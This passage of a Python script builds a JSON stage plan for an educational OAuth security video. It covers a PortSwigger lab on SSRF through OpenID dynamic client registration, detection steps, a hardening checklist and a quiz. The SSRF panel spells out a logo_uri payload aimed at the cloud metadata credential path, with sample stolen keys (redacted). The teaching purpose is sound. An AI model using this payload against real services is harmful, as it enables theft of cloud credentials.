 "visual_identity": "lab card / discovery browser / register body / logo_uri / logo fetch / metadata",
 "elements": [
  {
   "id": "lab",
   "type": "ArticleCard",
   "slot": "e00",
   "data": {
    "source": "PortSwigger",
    "date": "OAUTH AUTHENTICATION",
    "kicker": "WEB SECURITY ACADEMY",
    "headline": "Lab: SSRF via OpenID dynamic client registration",
    "body": [
     "Some client-specific data is used in an unsafe way by the OAuth service, which exposes a potential vector for SSRF."
    ]
   },
   "focus": [
    {
     "t": "masthead",
     "when": "portswigger sixth lab ssrf",
     "act": "reveal"
    },
    {
     "t": "date",
     "when": "oauth authentication lab",
     "act": "reveal"
    },
    {
     "t": "kicker",
     "when": "web security academy",
     "act": "reveal"
    },
    {
     "t": "headline",
     "when": "ssrf via openid dynamic client registration",
     "act": "reveal"
    },
    {
     "t": "body.0",
     "when": "client-specific data unsafe oauth service",
     "act": "reveal"
    },
    {
     "t": "body.1",
     "when": "potential vector for ssrf",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "reg",
   "type": "CodePanel",
   "slot": "e01",
   "data": {
    "title": "POST /reg",
    "language": "http",
    "lines": [
     "POST /reg HTTP/1.1",
     "Content-Type: application/json",
     "\"redirect_uris\": [\"https://example.com\"]"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "redirect uris example",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "logo",
   "type": "CodePanel",
   "slot": "e02",
   "data": {
    "title": "logo_uri",
    "language": "json",
    "lines": [
     "\"logo_uri\": \"http://169.254.169.254/latest/meta-data/iam/",
     "  security-credentials/admin/\"",
     "-> GET /client/CLIENT-ID/logo"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "client logo endpoint triggers fetch",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "config",
   "type": "BrowserScreen",
   "slot": "e03",
   "data": {
    "url": "https://oauth-YOUR-OAUTH-SERVER.oauth-server.net/.well-known/openid-configuration",
    "pageTitle": "openid-configuration",
    "page": [
     "\"issuer\": \"https://oauth-...oauth-server.net\",",
     "\"registration_endpoint\": \".../reg\""
    ],
    "pageTag": None
   },
   "focus": [
    {
     "t": "url",
     "when": "well-known slash openid-configuration",
     "act": "reveal"
    },
    {
     "t": "page.0",
     "when": "issuer oauth server",
     "act": "reveal"
    },
    {
     "t": "page.1",
     "when": "slash reg endpoint",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "fetch",
   "type": "CodePanel",
   "slot": "e04",
   "data": {
    "title": "GET /client/CLIENT-ID/logo",
    "language": "http",
    "lines": [
     "GET /client/CLIENT-ID/logo",
     "200 OK",
     "GET /latest/meta-data/iam/security-credentials/admin/"
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "provider fetching its own cloud",
     "act": "reveal"
    }
   ]
  },
  {
   "id": "meta",
   "type": "CodePanel",
   "slot": "e05",
   "data": {
    "title": "metadata",
    "language": "json",
    "lines": [
     "\"AccessKeyId\": \"ASIA...\",",
     "\"SecretAccessKey\": \"***\",",
     "\"Token\": \"***\""
    ],
    "reveal": True
   },
   "focus": [
    {
     "t": "line.0",
     "when": "secret access key stolen",
     "act": "reveal"
    }
   ]
  }
 ],
 "plan_sources": [S_LAB_SSRF]
})

# 11 --------------------------------------------------------------------------
blocks.append({
    "part": 4, "zone": "L/R SPLIT",
    "name": "Systematic detection across The OAuth Dance",
    "metaphor": "An inspector's route: four probe cards on the left, and a magnifier that walks a physical pipeline on the right, opening four checkpoints in order.",
    "visual_identity": "inspection route / magnifier probe / four checkpoints",
    "elements": [{
        "id": "route", "type": "MetaphorScene", "slot": "full",
        "data": {
            "layout": "route",
            "actors": [
                A("card", "p1", -430, -220, 760, 118,
                  title="1. Inspect /auth & /.well-known",
                  lines=["response_type, state entropy,", "PKCE code_challenge, /reg"], tone="mint"),
                A("card", "p2", -430, -85, 760, 118,
                  title="2. Probe redirect_uri Parser",
                  lines=["external host, subdomain suffix,",
                         "/../ traversal -> open redirect or postMessage"], tone="amber"),
                A("card", "p3", -430, 50, 760, 118,
                  title="3. Audit Callback & Token Binding",
                  lines=["drop/replay state, Referer leaks,",
                         "POST /authenticate tampering, cross-app token replay"], tone="coral"),
                A("card", "p4", -430, 185, 760, 118,
                  title="4. Test Account-Merge Rules",
                  lines=["unverified email collision", "& profile-linking CSRF"], tone="coral"),
                A("node", "k1", 470, -190, 300, 74, label="response_type", sub="state entropy", tone="mint"),
                A("node", "k2", 470, -60, 300, 74, label="redirect_uri Parser", sub="external host", tone="amber"),
                A("node", "k3", 470, 70, 300, 74, label="POST /authenticate tampering", sub="Referer leaks", tone="coral"),
                A("node", "k4", 470, 200, 300, 74, label="unverified email collision", sub="profile-linking CSRF", tone="coral"),
                A("probe", "probe", 700, -265, 220, 52, label="", tone="mint"),
            ],
            "links": [L("k1", "k2", tone="muted"), L("k2", "k3", tone="muted"),
                      L("k3", "k4", tone="muted")],
        },
        "focus": [
            {"t": "actor.p1", "when": "audit integrations four passes first inspect auth well-known response type state entropy pkce reg", "act": "slide"},
            {"t": "actor.k1", "when": "inspect auth endpoint", "act": "travel"},
            {"t": "actor.p2", "when": "second test redirect uri external host subdomain traversal", "act": "slide"},
            {"t": "actor.k2", "when": "redirect parser probe", "act": "travel"},
            {"t": "actor.p3", "when": "third callback state referer authenticate tampering replay", "act": "slide"},
            {"t": "actor.k3", "when": "callback token binding audit", "act": "travel"},
            {"t": "actor.p4", "when": "fourth unverified email collision profile linking csrf", "act": "slide"},
            {"t": "actor.k4", "when": "merge rules test accounts", "act": "travel"},
        ],
    }],
})

# 12 --------------------------------------------------------------------------
blocks.append({
    "part": 4, "zone": "FULL",
    "name": "OAuth verification checklist",
    "metaphor": "A sign-off board: four evidence rows clipped to the board, each punched with a check stamp as the narration clears it.",
    "visual_identity": "sign-off board / four clipped rows / punch stamps",
    "elements": [{
        "id": "board", "type": "MetaphorScene", "slot": "full",
        "data": {
            "layout": "signoff",
            "actors": [
                A("tag", "title", 0, -278, 760, 48,
                  label="OAuth Verification Checklist", tone="mint"),
                A("check", "r1", 0, -195, 1500, 98,
                  label="1. Record a baseline login across two owned test accounts before testing cross-account swaps",
                  state="todo", tone="mint"),
                A("check", "r2", 0, -75, 1500, 98,
                  label="2. Point redirect_uri, open-redirect, and subdomain probes strictly at controlled listeners",
                  state="todo", tone="mint"),
                A("check", "r3", 0, 45, 1500, 98,
                  label="3. Confirm server-side aud, iss, and email_verified checks rather than assuming /userinfo is enough",
                  state="todo", tone="mint"),
                A("check", "r4", 0, 165, 1500, 98,
                  label="4. Prove missing-state CSRF or account merging inside an isolated browser profile, never against real users",
                  state="todo", tone="mint"),
            ],
            "links": [],
        },
        "focus": [
            {"t": "actor.title", "when": "verification checklist four checks report", "act": "pulse"},
            {"t": "actor.r1", "when": "one baseline login two owned test accounts swaps", "act": "check"},
            {"t": "actor.r2", "when": "two redirect uri open redirect subdomain controlled listeners", "act": "check"},
            {"t": "actor.r3", "when": "three audience issuer email verified userinfo", "act": "check"},
            {"t": "actor.r4", "when": "four missing state csrf merge isolated profiles", "act": "check"},
        ],
    }],
})

# 13 --------------------------------------------------------------------------
blocks.append({
    "part": 5, "zone": "L/R SPLIT",
    "name": "Locking down The OAuth Dance end to end",
    "metaphor": "A lock-up bench: shield padlocks snap onto each handoff joint above, while the transport fixes and the identity fixes are laid out as two tool trays below.",
    "visual_identity": "lock-up bench / shield padlocks / two tool trays",
    "elements": [{
        "id": "locks", "type": "MetaphorScene", "slot": "full",
        "data": {
            "layout": "lockbench",
            "actors": [
                A("lock", "j1", -560, -175, 430, 86,
                  label="Client app -> OAuth provider", sub="redirect_uri", tone="coral"),
                A("lock", "j2", -20, -175, 430, 86,
                  label="Consent -> Token", tone="coral"),
                A("lock", "j3", 520, -175, 430, 86,
                  label="Client uses token", sub="audience", tone="coral"),
                A("card", "transport", -420, 70, 760, 210,
                  title="Transport",
                  lines=["1. Authorization Code + PKCE (S256)",
                         "implicit flow disabled",
                         "2. Session-bound cryptographic state",
                         "3. Exact byte-for-byte redirect_uri allowlist",
                         "Referrer-Policy: no-referrer"], tone="mint"),
                A("card", "identity", 430, 70, 700, 210,
                  title="Identity",
                  lines=["OpenID Connect signed ID Token",
                         "verify(idToken, jwks, { issuer: EXPECTED_ISS, audience: CLIENT_ID })",
                         "(iss, sub)", "email_verified === true",
                         "outbound URL allowlists on /reg"], tone="mint"),
                A("tag", "dns", 430, 210, 500, 44,
                  label="retired DNS records removed", tone="muted"),
            ],
            "links": [L("j1", "j2", tone="muted", dashed=True), L("j2", "j3", tone="muted", dashed=True)],
        },
        "focus": [
            {"t": "actor.j1", "when": "client app oauth provider handoff redirect lock", "act": "snap"},
            {"t": "actor.j2", "when": "consent token handoff referer lock", "act": "snap"},
            {"t": "actor.j3", "when": "token client uses handoff audience lock", "act": "snap"},
            {"t": "actor.transport", "when": "code pkce implicit state redirect allowlist referrer policy", "act": "slide"},
            {"t": "actor.identity", "when": "openid connect id token issuer audience iss sub email verified", "act": "slide"},
            {"t": "actor.dns", "when": "dns hygiene retired records no wildcards", "act": "stamp"},
        ],
    }],
})

# 14 --------------------------------------------------------------------------
blocks.append({
    "part": 5, "zone": "QUIZ CARD",
    "name": "Quiz 2: Auditing a patched Code + PKCE login",
    "metaphor": "A full-frame quiz card; every transport lock is closed, yet the account key is still cut from an unverified email instead of the immutable issuer+subject pair.",
    "visual_identity": "quiz board (patched login question)",
    "elements": [{
        "id": "quiz", "type": "QuizCard", "slot": "full",
        "data": {
            "question": "A team migrates to Authorization Code + PKCE, enforces exact redirect_uri matching, validates session-bound state, and verifies both iss and aud on the OpenID Connect ID token. On sign-in, the backend runs: user = db.findByEmail(idToken.email) || db.create(idToken.email) with a multi-tenant provider where contact email is editable and unverified. Is login now safe?",
            "options": [
                "1) Yes, PKCE, state, exact redirect_uri, iss, and aud close every OAuth flaw",
                "2) No, keying accounts on an unverified email instead of (iss, sub) still lets an attacker claim a victim's email in their own tenant and hijack the account",
                "3) Yes, signed JWTs automatically guarantee email ownership",
            ],
            "answer": 1,
        },
        "focus": [
            {"t": "question", "when": "pkce redirect uri state iss aud idtoken email multi-tenant unverified", "act": "hold"},
            {"t": "option.0", "when": "yes pkce state exact audience close flaws", "act": "reveal"},
            {"t": "option.1", "when": "no unverified email iss sub tenant hijack account", "act": "answer"},
            {"t": "option.2", "when": "signed jwts guarantee email ownership", "act": "reveal"},
        ],
    }],
})

# 15 --------------------------------------------------------------------------
blocks.append({
    "part": 6, "zone": "FULL",
    "name": "Recap: locking every step of The OAuth Dance",
    "metaphor": "The completed Dance returns once, every flaw cleared and every transition shielded; four summary plates anchor beneath it.",
    "visual_identity": "cleared Dance / four summary plates",
    "elements": [
        {
            "id": "dance", "type": "DanceBand", "slot": "topband",
            "data": {"title": "The OAuth Dance", "nodes": DANCE_NODES, "flaws": [], "ordered": True},
            "focus": [{"t": f"node.{i}", "when": w, "act": "pulse"} for i, w in enumerate(
                ["user", "client app", "oauth provider", "consent", "token", "client uses token"])],
        },
        {
            "id": "callouts", "type": "Checklist", "slot": "bottomrow",
            "data": {"title": "The OAuth Dance", "ordered": True, "rows": [
                {"text": "1. OAuth delegates permission (valet key); use OIDC for identity", "state": "done"},
                {"text": "2. Enforce Code + PKCE, session-bound state & no-referrer", "state": "done"},
                {"text": "3. Match redirect_uri byte-for-byte; eliminate open redirects & dangling DNS", "state": "done"},
                {"text": "4. Verify iss + aud, key on (iss, sub), and never auto-merge unverified emails", "state": "done"},
            ]},
            "focus": [
                {"t": "row.0", "when": "oauth permission valet key oidc identity", "act": "check"},
                {"t": "row.1", "when": "code pkce state no-referrer enforce", "act": "check"},
                {"t": "row.2", "when": "redirect uri byte-for-byte open redirects dangling dns", "act": "check"},
                {"t": "row.3", "when": "iss aud iss sub unverified emails", "act": "check"},
            ],
        },
    ],
})



# Every CodePanel line is a focus target: the line's own vocabulary is its
# material hint, so beats land on the line that matches what is being said.
for _b in blocks:
    for _el in _b["elements"]:
        if _el.get("type") == "ArticleCard":
            _n = len(_el["data"]["body"])
            _el["focus"] = [
                _f for _f in _el["focus"]
                if not _f["t"].startswith("body.") or int(_f["t"].split(".")[1]) < _n
            ]
        if _el.get("type") == "CodePanel":
            _el["focus"] = [
                {"t": f"line.{i}", "when": re.sub(r"[^a-z0-9]+", " ", _l.lower()).strip(), "act": "reveal"}
                for i, _l in enumerate(_el["data"]["lines"])
            ]
            if _el["data"].get("footer"):
                _el["focus"].append({
                    "t": "footer",
                    "when": re.sub(r"[^a-z0-9]+", " ", _el["data"]["footer"].lower()).strip(),
                    "act": "reveal",
                })


# Story-phase windows: where in the block's narration each panel belongs. The
# emitter uses this to break lexical ties (a March quote cannot land on the
# October column).
PHASES = {
 1: {"lab":[0,0.34],"login":[0,0.34],"authreq":[0.26,0.55],"authres":[0.30,0.58],"body":[0.44,0.80],"session":[0.72,1.0]},
 2: {"booking":[0,0.40],"chain-booking":[0.08,0.42],"noauth":[0.38,0.70],"chain-noauth":[0.42,0.74],
     "grammarly":[0.68,1.0],"chain-gram":[0.70,1.0]},
 6: {"lab":[0,0.24],"proxy":[0.08,0.42],"authreq":[0.12,0.42],"tamper":[0.40,0.74],"cookie":[0.62,0.92],"backend":[0.70,1.0]},
 8: {"lab":[0,0.32],"open":[0.42,0.78],"proxy":[0.68,1.0],"authurl":[0,0.42],"probes":[0.12,0.55],"frag":[0.40,0.92]},
 9: {"dns":[0,0.42],"quote":[0.18,0.56],"claim":[0.20,0.62],"lab":[0.50,0.86],"link":[0.52,0.88],"iframe":[0.66,1.0]},
 10: {"lab":[0,0.40],"config":[0.10,0.45],"reg":[0.22,0.60],"logo":[0.36,0.74],"fetch":[0.50,0.86],"meta":[0.66,1.0]},
}
for _bi, _b in enumerate(blocks, 1):
    for _el in _b["elements"]:
        _ph = PHASES.get(_bi, {}).get(_el["id"])
        if _ph:
            _el["phase"] = _ph


plan = {
    "script": SCRIPT,
    "captions": "captions.srt",
    "series": "OAUTH EXPLAINED",
    "version": 3,
    "dance_blocks": [3, 15],
    "standard": "Real-world material mandate: every named disclosure/product/lab is a researched facsimile (real masthead, headline, date, quoted passage); metaphors only for abstract mechanisms; the Dance is connective tissue only (build + recap); stage text = VISUAL material or recorded plan_sources.",
    "blocks": blocks,
}

out = HERE / "stage-plan-oauth.json"
out.write_text(json.dumps(plan, indent=1, ensure_ascii=False) + "\n", encoding="utf-8")
print(f"wrote {out} — {len(blocks)} blocks, "
      f"{sum(len(b['elements']) for b in blocks)} elements, "
      f"{sum(len(e['data'].get('actors', [])) for b in blocks for e in b['elements'])} actors")
